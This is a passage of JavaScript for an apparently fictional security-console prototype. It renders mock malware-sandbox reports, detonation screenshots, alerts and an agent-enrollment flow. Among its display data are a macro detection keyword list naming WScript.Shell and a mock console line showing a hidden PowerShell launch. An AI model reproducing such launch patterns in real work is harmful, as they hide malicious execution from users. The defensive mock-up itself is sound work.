  if (/Mach-O/.test(deep.type)) return { facts: [["Architecture", "arm64"], ["Minimum macOS", "13.0"], ["Hardened runtime", bad ? "No" : "Yes"], ["Notarized", bad ? "No" : "Yes (fictional)"]], tableTitle: "Segments", head: ["Segment", "Size", "Protection", "Entropy"], rows: [["__TEXT", "0x48000", "r-x", "6.10"], ["__DATA_CONST", "0x8000", "rw-", "3.22"], ["__DATA", "0x4000", "rw-", "2.05"], ["__LINKEDIT", "0x1c000", "r--", "5.47"]], imports: ["/usr/lib/libSystem.B.dylib", "/System/Library/Frameworks/Foundation.framework", ...(bad ? ["/System/Library/Frameworks/Security.framework"] : [])] };
  if (/macro-enabled/i.test(deep.type)) return { facts: [["VBA project", "Present"], ["Macro modules", "2"], ["Auto-exec trigger", "Auto_Open"], ["Suspicious keywords", "Shell, CreateObject, WScript.Shell"]], tableTitle: "OLE streams", head: ["Stream", "Size", "Type", "Flags"], rows: [["xl/vbaProject.bin", "18.4 KB", "VBA project", "macros"], ["VBA/ThisWorkbook", "1.1 KB", "VBA module", "—"], ["VBA/Module1", "3.6 KB", "VBA module", "auto-exec"], ["xl/workbook.xml", "2.2 KB", "XML", "—"]], imports: [], code: deep.deob };
  if (/script/i.test(deep.type)) return { facts: [["Encoding", /UTF-16/.test(deep.type) ? "UTF-16LE" : "ASCII"], ["Lines", String(n(0, 180) + 12)], ["Obfuscation layers", /PowerShell/.test(deep.type) ? "2 (Base64, string concat)" : "0"], ["Interpreter", /PowerShell/.test(deep.type) ? "powershell.exe" : "/bin/bash"]], rows: [], imports: [], code: deep.deob };
  return { facts: [["Container", deep.type], ["Embedded objects", bad ? "1 executable" : "None"], ["Macros", "None"]], rows: [], imports: [] };
}
function desktopSvg(vm, windows, cursor, label) {
  const mac = vm === "mac14", linux = vm === "ubu22";
  const bar = mac ? `<rect width="320" height="9" fill="#1c2129"/><text x="6" y="6.5" font-size="5" fill="#c9d1d9">  Finder   File   Edit   View</text>` : linux ? `<rect width="320" height="9" fill="#111"/><text x="140" y="6.5" font-size="5" fill="#c9d1d9">Activities</text>` : `<rect y="188" width="320" height="12" fill="#1b1f24"/><rect x="5" y="191" width="6" height="6" fill="#79b8ff"/><text x="282" y="196" font-size="5" fill="#c9d1d9">10:42</text>`;
  const grid = w => Array.from({ length: Math.floor((w.h - 32) / 8) }, (_, i) => `<line x1="${w.x}" x2="${w.x + w.w}" y1="${w.y + 30 + i * 8}" y2="${w.y + 30 + i * 8}" stroke="#d0d7de" stroke-width=".4"/>`).join("") + Array.from({ length: Math.floor(w.w / 34) }, (_, i) => `<line y1="${w.y + 22}" y2="${w.y + w.h}" x1="${w.x + 14 + i * 34}" x2="${w.x + 14 + i * 34}" stroke="#d0d7de" stroke-width=".4"/>`).join("");
  const draw = w => `<rect x="${w.x}" y="${w.y}" width="${w.w}" height="${w.h}" fill="${w.fill || "#f6f8fa"}" stroke="#57606a" stroke-width=".5"/><rect x="${w.x}" y="${w.y}" width="${w.w}" height="10" fill="${w.titleFill || "#d0d7de"}"/><text x="${w.x + 4}" y="${w.y + 7}" font-size="5.5" fill="${w.titleColor || "#24292f"}">${escapeHtml(w.title)}</text>${w.grid ? grid(w) : ""}${w.banner ? `<rect x="${w.x}" y="${w.y + 10}" width="${w.w}" height="11" fill="#fff4ce"/><text x="${w.x + 4}" y="${w.y + 17.5}" font-size="5" fill="#5c4400">${escapeHtml(w.banner)}</text><rect x="${w.x + w.w - 48}" y="${w.y + 12}" width="42" height="7" fill="${w.bannerActive ? "#79b8ff" : "#ffffff"}" stroke="#9a6700" stroke-width=".4"/><text x="${w.x + w.w - 44}" y="${w.y + 17}" font-size="4.6" fill="#24292f">Enable Content</text>` : ""}${(w.lines || []).map((line, i) => `<text x="${w.x + 5}" y="${w.y + 19 + i * 8}" font-size="5.2" font-family="monospace" fill="${w.textColor || "#24292f"}">${escapeHtml(line)}</text>`).join("")}${w.progress != null ? `<rect x="${w.x + 10}" y="${w.y + w.h - 18}" width="${w.w - 20}" height="5" fill="#d0d7de"/><rect x="${w.x + 10}" y="${w.y + w.h - 18}" width="${(w.w - 20) * w.progress}" height="5" fill="#2f81f7"/>` : ""}`;
  const pointer = cursor ? `<path d="M${cursor[0]} ${cursor[1]} l0 9 l2.5 -2.2 l2 4 l1.4 -.7 l-2 -4 l3.3 0 z" fill="#fff" stroke="#000" stroke-width=".4"/>` : "";
  return `<svg viewBox="0 0 320 200" role="img" aria-label="${escapeHtml(label)}"><rect width="320" height="200" fill="${mac ? "#2d3b4c" : linux ? "#3b2f3f" : "#17375e"}"/>${bar}${windows.map(draw).join("")}${pointer}</svg>`;
}
function screenshotsOf(sample, deep, env) {
  const name = fileName(sample.path);
  const windows = env.vm.startsWith("win");
  const [a, b, c, d] = [.05, .2, .5, .9].map(f => Math.round(env.timeout * f));
  const term = (title, lines) => ({ x: 36, y: 40, w: 240, h: 92, title, fill: "#0d1117", titleFill: "#30363d", titleColor: "#e6edf3", textColor: "#c9d1d9", lines });
  const commands = deep.tree.slice(1).map(([proc, , , args]) => `${windows ? ">" : "$"} ${proc} ${args}`.slice(0, 52));
  let frames;
  if (/macro-enabled/i.test(deep.type)) {
    const excel = { x: 18, y: 18, w: 284, h: 160, title: `${name} - Excel`, titleFill: "#1a7f37", titleColor: "#fff", grid: true, banner: "SECURITY WARNING  Macros have been disabled." };
    frames = [[a, "Document opened · macros disabled", [excel]], [b, env.interact ? "Emulated user clicks “Enable Content”" : "No user activity · macros stay disabled", [{ ...excel, bannerActive: env.interact }], env.interact ? [282, 34] : null], [c, env.interact ? "cmd.exe window flashes briefly" : "Idle", env.interact ? [{ ...excel, banner: "" }, term("C:\\Windows\\system32\\cmd.exe", ["C:\\> powershell -w hidden …"])] : [excel]], [d, "Document idle · detonation ends", [{ ...excel, banner: env.interact ? "" : excel.banner }]]];
  } else if (/PowerShell/.test(deep.type)) {
    frames = [[a, "Script launched from Temp folder", [{ x: 30, y: 30, w: 180, h: 96, title: "File Explorer — Temp", lines: [name, "x64.dat"] }]], [b, "Hidden PowerShell window visible for ~200 ms", [{ ...term("Windows PowerShell", ["PS> (decoding payload…)", ...commands.slice(1, 3)]), fill: "#012456", titleFill: "#012456" }]], [c, "Desktop idle · activity continues in background", []], [d, "Desktop idle", []]];
  } else if (/script|ELF/i.test(deep.type)) {
    frames = [[a, "Sample executed from a terminal", [term("Terminal", commands.slice(0, 1))]], [b, "Child processes spawned", [term("Terminal", commands.slice(0, 3))]], [c, "Terminal closed · process keeps running", []], [d, "Desktop idle", []]];
  } else if (sample.verdict !== "Clean") {
    const dialog = { x: 80, y: 60, w: 160, h: 70, title: `${name}`, lines: ["Updating components…"] };
    frames = [[a, "Fake updater dialog shown", [{ ...dialog, progress: .2 }]], [b, "Progress bar advances", [{ ...dialog, progress: .6 }]], [c, "Dialog closes · persistence written", []], [d, "Desktop idle", []]];
  } else {
    const app = { x: 40, y: 30, w: 230, h: 120, title: name, lines: ["Document loaded", "No prompts or child windows"] };
    frames = [[a, "Application opened normally", [app]], [b, env.interact ? "Emulated scrolling and clicks" : "Idle", [app], env.interact ? [160, 90] : null], [c, "No suspicious UI", [app]], [d, "Application idle", [app]]];
  }
  return frames.map(([seconds, caption, items, cursor]) => ({ seconds, caption, svg: desktopSvg(env.vm, items, cursor, `Sandbox screenshot at ${seconds} seconds: ${caption}`) }));
}
function downloadReport(sample) {
  const deep = deepProfiles[fileName(sample.path)] || cleanDeep(sample.path, sample);
  const env = envOf(sample);
  const report = { note: "Fictional October sandbox report generated by a UI prototype", reportId: reportId(sample), submission: sample.id, file: { name: fileName(sample.path), path: sample.path, size: sample.size, type: deep.type, sha256: sample.sha256 }, source: endpointById(sample.endpoint).name, environment: { vm: vmImages[env.vm], timeoutSeconds: env.timeout, network: env.network, userActivity: env.interact }, verdict: sample.verdict, score: sample.score, family: sample.family, signatures: signaturesOf(sample, deep).map(([severity, text]) => ({ severity, text })), detections: `${deep.engines}/62`, mitre: sample.techniques, network: deep.connections.map(([proto, host, port, service]) => ({ proto, host, port, service })), http: deep.http || [], yara: deep.yara, iocs: [sample.sha256, ...sample.network] };
  const url = URL.createObjectURL(new Blob([JSON.stringify(report, null, 2)], { type: "application/json" }));
  const anchor = Object.assign(document.createElement("a"), { href: url, download: `october-report-${reportId(sample)}.json` });
  document.body.append(anchor);
  anchor.click();
  anchor.remove();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}
function analysisView(id) {
  const sample = sampleByReport(id);
  if (!sample) return `<a class="back-link" href="#sandbox">${icon("chevron")} Malware sandbox</a>${heading("Threat analysis", "Report not found", `No completed analysis matches report ID ${escapeHtml(id)}.`)}${link("sandbox", "Back to sandbox")}`;
  const deep = deepProfiles[fileName(sample.path)] || cleanDeep(sample.path, sample);
  const endpoint = endpointById(sample.endpoint);
  const verdict = sample.verdict.toLowerCase();
  const total = 62;
  const md5 = fakeHash(`${sample.path}md5`).slice(0, 32);
  const sha1 = fakeHash(`${sample.path}sha1`).slice(0, 40);
  const t = sample.submitted;
  const env = envOf(sample);
  const stat = staticOf(sample, deep);
  const signatures = signaturesOf(sample, deep);
  const av = avResults(sample, deep);
  const shots = screenshotsOf(sample, deep, env);
  const dropped = deep.files.filter(([op]) => op === "Created").map(([, path]) => [path, /\.dat|\.enc|\.hiv/.test(path) ? "Binary data" : /\.plist/.test(path) ? "XML property list" : /\.json/.test(path) ? "JSON" : "Data", `${(parseInt(fakeHash(path).slice(0, 3), 16) % 400 + 2) / 10} KB`, fakeHash(path).slice(0, 16) + "…"]);
  const s = 1000;
  const det = t + 9 * s;
  const timeline = [
    [t, "Retrieval requested from " + endpoint.name],
    [t + 4 * s, "File received · hashes computed"],
    [t + 6 * s, "Static analysis · " + deep.type],
    [det, `Detonation started on ${vmImages[env.vm]} · ${env.network}`],
    ...(deep.tree.length > 1 ? [[det + 3 * s, `Process ${deep.tree[1][0]} (PID ${deep.tree[1][1]}) spawned`]] : []),
    ...(deep.connections.length ? [[det + 7 * s, `Outbound connection to ${deep.connections[0][1]}:${deep.connections[0][2]}`]] : []),
    [det + env.timeout * s, `Detonation ended after ${env.timeout}s · memory dump and PCAP captured`],
    [det + (env.timeout + 18) * s, `Verdict: ${sample.verdict} · score ${sample.score}/100`]
  ];
  const list = (items, emptyText) => items.length ? `<ul class="report-list">${items.map(item => `<li>${escapeHtml(item)}</li>`).join("")}</ul>` : `<p class="muted-text">${emptyText}</p>`;
  const table = (head, rows, emptyText, cls = "") => rows.length ? `<div class="table-wrap"><table class="analysis-table ${cls}"><thead><tr>${head.map(h => `<th>${h}</th>`).join("")}</tr></thead><tbody>${rows.map(row => `<tr>${row.map(cell => `<td>${escapeHtml(cell)}</td>`).join("")}</tr>`).join("")}</tbody></table></div>` : `<p class="muted-text pad">${emptyText}</p>`;
  const panel = (title, body, extra = "") => `<div class="panel ${extra}"><div class="panel-header compact"><h2 class="panel-title">${title}</h2></div><div class="analysis-body">${body}</div></div>`;
  const action = (name, label, cls = "") => `<button class="button ${cls}" data-analysis-action="${name}" data-id="${reportId(sample)}">${label}</button>`;
  return `<a class="back-link" href="#sandbox">${icon("chevron")} Malware sandbox</a>
    ${heading(`Analysis report · <span class="mono">${reportId(sample)}</span> · ${sample.id}`, `${escapeHtml(fileName(sample.path))} ${badge(sample.verdict)}`, `Pulled from <a class="link-button" href="#endpoints/${endpoint.id}">${escapeHtml(endpoint.name)}</a> · ${escapeHtml(sample.path)}`,
      `${sample.verdict !== "Clean" ? action("quarantine", "Quarantine file (simulated)", "danger") + action("block", "Block hash (simulated)") : ""}${action("hunt", "Hunt across fleet (simulated)")}`)}
    <div class="info-callout sandbox-banner">${icon("lock")} Dummy report. All indicators, hashes, and behaviors are fictional; no file was retrieved or executed.</div>
    <div class="stat-grid">
      ${statPanel("Threat score", `${sample.score}<small>/100</small>`, sample.score >= 80 ? COLORS.red : sample.score >= 40 ? COLORS.yellow : COLORS.green, `<div class="score-meter"><div class="score-meter-fill score-${verdict}" style="width:${sample.score}%"></div></div>`)}
      ${statPanel("Verdict", sample.verdict, sample.verdict === "Malicious" ? COLORS.red : sample.verdict === "Suspicious" ? COLORS.yellow : COLORS.green, escapeHtml(sample.family))}
      ${statPanel("Detections", `${deep.engines}<small>/${total}</small>`, deep.engines ? COLORS.red : COLORS.green, "Fictional AV engines")}
      ${statPanel("MITRE techniques", sample.techniques.length, sample.techniques.length ? COLORS.yellow : COLORS.green, "Mapped ATT&amp;CK IDs")}
      ${statPanel("Network IOCs", sample.network.length, sample.network.length ? COLORS.yellow : COLORS.green, `${deep.connections.length} connection${deep.connections.length === 1 ? "" : "s"}`)}
      ${statPanel("Entropy", deep.entropy.toFixed(2), deep.entropy > 7 ? COLORS.yellow : COLORS.blue, deep.entropy > 7 ? "Likely packed" : "Normal range")}
    </div>
    <div class="analysis-grid">
      ${panel("File details", `<dl class="detail-list"><div><dt>File type</dt><dd>${escapeHtml(deep.type)}</dd></div><div><dt>Size</dt><dd>${sample.size}</dd></div><div><dt>Signature</dt><dd>${escapeHtml(deep.signer)}</dd></div><div><dt>MD5</dt><dd class="mono">${md5}</dd></div><div><dt>SHA-1</dt><dd class="mono">${sha1}</dd></div><div><dt>SHA-256</dt><dd class="mono">${sample.sha256}</dd></div><div><dt>Submitted</dt><dd>${new Date(sample.submitted).toLocaleString()}</dd></div></dl>`)}
      ${panel("Analysis environment", `<dl class="detail-list"><div><dt>VM image</dt><dd>${escapeHtml(vmImages[env.vm])}</dd></div><div><dt>Detonation time</dt><dd>${env.timeout}s</dd></div><div><dt>Network</dt><dd>${escapeHtml(env.network)}</dd></div><div><dt>User activity</dt><dd>${env.interact ? "Emulated (mouse, clicks, scrolling)" : "Off"}</dd></div><div><dt>Retrieval</dt><dd>October agent · AES-256 encrypted ZIP (password: infected)</dd></div><div><dt>Analysis ID</dt><dd class="mono">${sample.id} · ${reportId(sample)}</dd></div></dl><div class="artifact-buttons">${action("json", `${icon("download")} Export report (JSON)`)}${action("pcap", "PCAP (simulated)")}${action("memdump", "Memory dump (simulated)")}</div>`)}
      ${panel(`Signatures <span class="count-pill">${signatures.length}</span>`, `<ul class="signatures">${signatures.map(([level, text]) => `<li class="sig sig-${level}"><span class="sig-level">${level}</span>${escapeHtml(text)}</li>`).join("")}</ul>`, "span-2")}
      ${panel("Detonation screenshots", `<div class="shots">${shots.map(shot => `<figure class="shot">${shot.svg}<figcaption><span class="mono">+${shot.seconds}s</span> ${escapeHtml(shot.caption)}</figcaption></figure>`).join("")}</div><p class="muted-text small-note">Rendered mock captures of the analysis VM; not real screenshots.</p>`, "span-2")}
      ${panel("Analysis timeline", `<ol class="timeline">${timeline.map(([time, text]) => `<li><span class="mono">${new Date(time).toLocaleTimeString([], { hour: "2-digit", minute: "2-digit", second: "2-digit" })}</span>${escapeHtml(text)}</li>`).join("")}</ol>`)}
      ${panel("Process tree", `<ul class="process-tree">${deep.tree.map(([name, pid, depth, args]) => `<li style="--depth:${depth}"><span class="proc-name">${escapeHtml(name)}</span> <span class="mono muted-text">PID ${pid}</span>${args ? `<div class="mono proc-args">${escapeHtml(args)}</div>` : ""}</li>`).join("")}</ul>`)}
      ${panel("Static analysis", `<dl class="detail-list">${stat.facts.map(([key, value]) => `<div><dt>${escapeHtml(key)}</dt><dd${/hash|point/i.test(key) ? ' class="mono"' : ""}>${escapeHtml(value)}</dd></div>`).join("")}</dl>${stat.rows.length ? `<h3 class="sub-h">${stat.tableTitle}</h3>${table(stat.head, stat.rows, "")}` : ""}${stat.imports.length ? `<h3 class="sub-h">Imports</h3>${list(stat.imports, "")}` : ""}${stat.code ? `<h3 class="sub-h">Deobfuscated content</h3><pre class="strings">${escapeHtml(stat.code)}</pre>` : ""}`)}
      ${panel("Engine detections", `<div class="table-wrap"><table class="analysis-table"><thead><tr><th>Engine</th><th>Result</th></tr></thead><tbody>${av.map(([engine, result]) => `<tr><td>${escapeHtml(engine)}</td><td class="mono ${result === "Undetected" ? "muted-text" : "av-hit"}">${escapeHtml(result)}</td></tr>`).join("")}</tbody></table></div><p class="muted-text small-note">Showing ${av.length} of ${total} fictional engines · ${deep.engines} detections in total.</p>`)}
      ${panel("Network connections", table(["Proto", "Destination", "Port", "Service", "Sent"], deep.connections.map(row => row.map(String)), env.network.startsWith("Offline") ? "Network disabled for this run." : "No network activity observed.") + `<h3 class="sub-h">DNS</h3>${list(deep.dns, "No DNS lookups.")}`)}
      ${panel("HTTP requests", table(["Method", "Host", "URI", "Status", "User-Agent"], deep.http || [], deep.connections.length ? "Traffic was TLS-encrypted; only SNI was captured." : "No HTTP traffic.", "wrap-words"))}
      ${panel("File system &amp; registry", table(["Operation", "Path"], [...deep.files, ...deep.registry.map(([op, key]) => [`Registry ${op.toLowerCase()}`, key])], "No persistent changes."))}
      ${panel("Dropped files", table(["Path", "Type", "Size", "SHA-256"], dropped, "No files dropped."))}
      ${panel("MITRE ATT&amp;CK", sample.techniques.length ? `<div class="technique-chips">${sample.techniques.map(item => `<span class="technique"><strong class="mono">${escapeHtml(item.split(" ")[0])}</strong>${escapeHtml(item.split(" ").slice(1).join(" "))}</span>`).join("")}</div>` : `<p class="muted-text">No techniques mapped.</p>`)}
      ${panel("YARA matches &amp; strings", `${deep.yara.length ? `<div class="technique-chips">${deep.yara.map(rule => `<span class="technique yara mono">${escapeHtml(rule)}</span>`).join("")}</div>` : `<p class="muted-text">No YARA rules matched.</p>`}<h3 class="sub-h">Notable strings</h3><pre class="strings">${deep.strings.map(escapeHtml).join("\n")}</pre>`)}
      ${panel("Indicators of compromise", list([`SHA-256 ${sample.sha256}`, ...sample.network, ...dropped.map(([path]) => `Dropped ${path}`)], "No IOCs extracted."))}
    </div>`;
}
function subRoute(name) {
  const match = location.hash.match(new RegExp("^#" + name + "/([\\w-]+)$", "i"));
  return match ? match[1] : null;
}
function endpointDetailId() {
  const match = location.hash.match(/^#endpoints\/([\w-]+)$/i);
  return match ? match[1].toUpperCase() : null;
}
function route() {
  const name = location.hash.slice(1).split("/")[0].toLowerCase();
  return routes.includes(name) ? name : "overview";
}
function render() {
  referenceTime = Date.now();
  const current = route();
  const titles = { overview: "Overview", endpoints: "Endpoints", alerts: "Alerts", policies: "Policies", sandbox: "Malware sandbox", settings: "Settings" };
  const deviceId = current === "endpoints" ? endpointDetailId() : null;
  const device = deviceId && endpointById(deviceId);
  const analysisId = current === "sandbox" ? subRoute("sandbox")?.toLowerCase() : null;
  const analysisSample = analysisId && sampleByReport(analysisId);
  const label = device ? `${titles[current]} / ${device.name}` : analysisSample ? `${titles[current]} / ${analysisId}` : titles[current];
  document.title = `October — ${label}`;
  document.querySelector("#breadcrumb-current").textContent = label;
  document.querySelectorAll("[data-route]").forEach(element => {
    const active = element.dataset.route === current;
    element.classList.toggle("active", active);
    if (active) element.setAttribute("aria-current", "page");
    else element.removeAttribute("aria-current");
  });
  document.querySelector("#nav-alert-count").textContent = alerts.filter(alert => alert.status !== "Resolved").length;
  main.innerHTML = deviceId ? endpointDetailView(deviceId) : analysisId ? analysisView(analysisId) : ({ overview, endpoints: endpointsView, alerts: alertsView, policies: policiesView, sandbox: sandboxView, settings: settingsView })[current]();
}
function details(type, id) {
  if (type === "enroll") return enrollDrawer();
  if (type === "sample") {
    const sample = samples.find(item => item.id === id);
    if (!sample) return "";
    const list = items => items.length ? `<ul class="report-list">${items.map(item => `<li>${escapeHtml(item)}</li>`).join("")}</ul>` : "<p>None observed.</p>";
    const done = sample.status === "Complete";
    const body = sample.status === "Failed"
      ? `<p>${escapeHtml(sample.error)}</p>`
      : done
        ? `<div class="score-meter"><div class="score-meter-fill score-${sample.verdict.toLowerCase()}" style="width:${sample.score}%"></div></div><p>Threat score ${sample.score}/100 · Family: ${escapeHtml(sample.family)}</p><h3>Observed behaviors</h3>${list(sample.behaviors)}<h3>Network indicators</h3>${list(sample.network)}<h3>MITRE ATT&amp;CK techniques</h3>${list(sample.techniques)}`
        : `${stageCell(sample, "dstage")}<ol class="pipeline">${STAGES.map((stage, index) => `<li class="${index < STAGES.indexOf(sample.status) ? "done" : index === STAGES.indexOf(sample.status) ? "current" : ""}">${escapeHtml(stage)}</li>`).join("")}</ol><p class="muted-text">${escapeHtml(vmImages[envOf(sample).vm])} · ${envOf(sample).timeout}s · ${escapeHtml(envOf(sample).network)}</p>`;
    return `<div class="drawer-head"><div><p class="eyebrow">Sandbox report · ${sample.id}</p><h2 id="drawer-title">${escapeHtml(fileName(sample.path))}</h2></div><button class="icon-button" data-close-drawer aria-label="Close details">${icon("close")}</button></div><div class="drawer-body">${done ? badge(sample.verdict) : sample.status === "Failed" ? badge("Failed") : `<span class="badge low">In progress</span>`}${body}<h3>File information</h3><dl class="detail-list"><div><dt>Source endpoint</dt><dd>${escapeHtml(endpointById(sample.endpoint).name)}</dd></div><div><dt>Path</dt><dd>${escapeHtml(sample.path)}</dd></div><div><dt>Size</dt><dd>${sample.size}</dd></div><div><dt>SHA-256</dt><dd class="mono">${sample.sha256}</dd></div><div><dt>Submitted</dt><dd>${formatTime(sample.submitted)}</dd></div></dl><div class="info-callout drawer-note">Dummy report. Results are fictional and no file was retrieved or executed.</div></div>`;
  }
  const alert = alerts.find(item => item.id === id);
  if (!alert) return "";
  return `<div class="drawer-head"><div><p class="eyebrow">Alert details · ${alert.id}</p><h2 id="drawer-title">${escapeHtml(alert.title)}</h2></div><button class="icon-button" data-close-drawer aria-label="Close details">${icon("close")}</button></div><div class="drawer-body">${badge(alert.severity)} ${badge(alert.status)}<p>${escapeHtml(alert.description)}</p><h3>Detection details</h3><dl class="detail-list"><div><dt>Endpoint</dt><dd><a class="link-button" href="#endpoints/${alert.endpoint}">${escapeHtml(endpointById(alert.endpoint).name)}</a></dd></div><div><dt>Category</dt><dd>${escapeHtml(alert.category)}</dd></div><div><dt>Process</dt><dd>${escapeHtml(alert.process)}</dd></div><div><dt>Technique</dt><dd>${escapeHtml(alert.technique)}</dd></div><div><dt>Detected</dt><dd>${formatTime(alert.created)}</dd></div></dl><h3>Response actions</h3><div class="drawer-actions">${alert.status === "Open" ? `<button class="button" data-action="investigate" data-id="${alert.id}">Simulate investigation</button>` : ""}${alert.status !== "Resolved" ? `<button class="button primary" data-action="resolve" data-id="${alert.id}">Simulate resolve</button>` : `<button class="button" data-action="reopen" data-id="${alert.id}">Simulate reopen</button>`}</div><div class="info-callout drawer-note">Mock action only. Changes are kept in this browser session and do not affect real alerts.</div></div>`;
}
function openDrawer(type, id) {
  const content = details(type, id);
  if (!content) return;
  lastFocused = document.activeElement;
  state.drawer = { type, id };
  overlay.innerHTML = `<div class="scrim"><section class="drawer" role="dialog" aria-modal="true" aria-labelledby="drawer-title">${content}</section></div>`;
  document.body.style.overflow = "hidden";
  overlay.querySelector("[data-close-drawer]").focus();
}
function refreshDrawer() {
  if (state.drawer) overlay.querySelector(".drawer").innerHTML = details(state.drawer.type, state.drawer.id);
}
function closeDrawer() {
  const previousDrawer = state.drawer;
  overlay.innerHTML = "";
  document.body.style.overflow = "";
  state.drawer = null;
  if (lastFocused && lastFocused.isConnected) lastFocused.focus();
  else {
    const row = previousDrawer && main.querySelector(`[data-detail="${previousDrawer.type}"][data-id="${previousDrawer.id}"]`);
    (row || main).focus();
  }
}
function recordActivity(text, detail, iconName) {
  activities.unshift({ time: Date.now(), text, detail, icon: iconName });
}
function refreshPreservingFocus() {
  const active = document.activeElement;
  const inDrawer = active && overlay.contains(active);
  const id = active && main.contains(active) ? active.id : null;
  const caret = id && active.selectionStart != null ? active.selectionStart : null;
  render();
  refreshDrawer();
  if (inDrawer) overlay.querySelector("[data-close-drawer]")?.focus();
  if (id && document.getElementById(id)) {
    const element = document.getElementById(id);
    element.focus();
    if (caret != null) element.setSelectionRange(caret, caret);
  }
}
const osOptions = ["Windows 11", "macOS 14.5", "Ubuntu 22.04"];
const groupOptions = ["Engineering", "Finance", "Design", "Infrastructure", "Sales", "Operations"];
const hardwareTemplates = {
  Windows: { cpu: "Intel Core Ultra 7 155U", cores: 12, base: 1.7, boost: 4.8, ram: 16, idleTemp: 40, cpuMean: 22, memMean: 48, netMean: 14, volumes: [{ name: "C:", total: 512, used: 96 }] },
  macOS: { cpu: "Apple M3", cores: 8, base: 3.2, boost: 4.05, ram: 16, idleTemp: 34, cpuMean: 20, memMean: 52, netMean: 16, volumes: [{ name: "Macintosh HD", total: 512, used: 74 }] },
  Ubuntu: { cpu: "AMD EPYC 7313P", cores: 16, base: 3.0, boost: 3.7, ram: 64, idleTemp: 42, cpuMean: 35, memMean: 40, netMean: 60, volumes: [{ name: "/", total: 200, used: 22 }, { name: "/var", total: 500, used: 41 }] }
};
const installCommand = (os, token) => os.startsWith("Windows")
  ? `msiexec /i OctoberAgent-2.4.1.msi /qn ENROLL_TOKEN=${token}`
  : os.startsWith("macOS")
    ? `sudo installer -pkg OctoberAgent-2.4.1.pkg -target / && sudo octoberctl enroll --token ${token}`
    : `sudo dpkg -i october-agent_2.4.1_amd64.deb && sudo octoberctl enroll --token ${token}`;
function enrollDrawer() {
  const e = state.enroll;
  const steps = ["Device details", "Install agent", "Verify check-in"];
  const current = { details: 0, install: 1, waiting: 2, done: 2 }[e.step];
  const stepper = `<ol class="stepper">${steps.map((label, index) => `<li class="${index < current || e.step === "done" ? "complete" : index === current ? "active" : ""}"><span>${index < current || e.step === "done" ? icon("check") : index + 1}</span>${label}</li>`).join("")}</ol>`;
  const head = `<div class="drawer-head"><div><p class="eyebrow">Enroll endpoint</p><h2 id="drawer-title">Add a new endpoint</h2></div><button class="icon-button" data-close-drawer aria-label="Close add endpoint">${icon("close")}</button></div>`;
  let body = "";
  if (e.step === "details") {
    body = `<form id="enroll-form" class="enroll-form" novalidate>
      <label class="field"><span>Device name</span><input class="text-input" id="enroll-name" name="name" value="${escapeHtml(e.name)}" placeholder="ACME-WIN-071" autocomplete="off" aria-describedby="enroll-hint" ${e.error ? 'aria-invalid="true"' : ""}><small id="enroll-hint" class="${e.error ? "field-error" : ""}">${e.error ? escapeHtml(e.error) : "3–30 letters, numbers, or hyphens. Must be unique."}</small></label>
      <label class="field"><span>Assigned user</span><input class="text-input" id="enroll-user" name="user" value="${escapeHtml(e.user)}" placeholder="Optional — e.g. Jordan Davis" autocomplete="off"></label>
      <label class="field"><span>Operating system</span><select class="select" id="enroll-os" name="os">${options(osOptions, e.os)}</select></label>
      <label class="field"><span>Group</span><select class="select" id="enroll-group" name="group">${options(groupOptions, e.group)}</select></label>
      <p class="muted-text">The group determines which policy is applied after enrollment.</p>
      <div class="drawer-actions"><button class="button primary" type="submit">Generate enrollment token ${icon("arrow")}</button><button class="button" type="button" data-close-drawer>Cancel</button></div>
    </form>`;
  } else if (e.step === "install") {
    body = `<p>Run this on <strong>${escapeHtml(e.name)}</strong> with administrator privileges. The token expires in 24 hours and can be used once.</p>
      <dl class="detail-list"><div><dt>Enrollment token</dt><dd class="mono">${e.token}</dd></div><div><dt>Group / policy</dt><dd>${escapeHtml(e.group)} · Standard protection</dd></div><div><dt>Agent version</dt><dd>2.4.1</dd></div></dl>
      <h3>Install command · ${escapeHtml(e.os)}</h3><pre class="strings install-cmd" id="install-cmd">${escapeHtml(installCommand(e.os, e.token))}</pre>
      <div class="drawer-actions"><button class="button" type="button" data-enroll="copy">Copy command</button><button class="button" type="button" data-enroll="download">Download installer (simulated)</button></div>
      <div class="info-callout drawer-note">Fictional package and token. Nothing is downloaded and no device is contacted.</div>
      <div class="drawer-actions"><button class="button primary" type="button" data-enroll="checkin">Simulate agent check-in</button><button class="button" type="button" data-enroll="back">Back</button></div>`;
  } else if (e.step === "waiting") {
    body = `<p>Waiting for <strong>${escapeHtml(e.name)}</strong> to check in…</p><div class="score-meter"><div class="score-meter-fill progress pulse" style="width:60%"></div></div><p class="muted-text">Agent installed · verifying token · applying policy (simulated)</p>`;
  } else {
    const endpoint = endpointById(e.endpointId);
    body = `<div class="enroll-success">${icon("check")}<div><strong>${escapeHtml(endpoint.name)} enrolled</strong><p class="muted-text">Assigned ${endpoint.id} · ${escapeHtml(endpoint.group)} · policy applied</p></div></div>
      <dl class="detail-list"><div><dt>Endpoint ID</dt><dd>${endpoint.id}</dd></div><div><dt>IP address</dt><dd>${endpoint.ip}</dd></div><div><dt>Operating system</dt><dd>${escapeHtml(endpoint.os)}</dd></div><div><dt>Status</dt><dd>${badge(endpoint.status)}</dd></div></dl>
      <div class="drawer-actions"><button class="button primary" type="button" data-enroll="open">Open endpoint dashboard ${icon("arrow")}</button><button class="button" type="button" data-enroll="another">Add another</button></div>
      <div class="info-callout drawer-note">Mock enrollment. The device exists only in this browser session.</div>`;
  }
  return `${head}<div class="drawer-body">${stepper}${body}</div>`;
}
function submitEnrollment(form) {
  const e = state.enroll;
  const data = new FormData(form);
  Object.assign(e, { name: String(data.get("name")).trim().toUpperCase(), user: String(data.get("user")).trim(), os: data.get("os"), group: data.get("group") });
  e.error = !e.name ? "Device name is required."
    : !/^[A-Z0-9-]{3,30}$/.test(e.name) ? "Use 3–30 letters, numbers, or hyphens."
    : endpoints.some(endpoint => endpoint.name === e.name) ? `${e.name} is already enrolled.`
    : "";
  if (e.error) { refreshDrawer(); document.getElementById("enroll-name").focus(); return; }
  e.token = `OCT-${fakeHash(e.name + Date.now()).slice(0, 4).toUpperCase()}-${fakeHash(e.name).slice(4, 8).toUpperCase()}-${fakeHash(e.group + e.os).slice(0, 4).toUpperCase()}`;
  e.step = "install";
  refreshDrawer();
  overlay.querySelector('[data-enroll="checkin"]').focus();
}
function handleEnrollAction(name) {
  const e = state.enroll;
  if (name === "copy") {
    const text = document.getElementById("install-cmd").textContent;
    (navigator.clipboard?.writeText(text) || Promise.reject()).then(() => showToast("Install command copied."), () => showToast("Copy unavailable here — select the command manually."));
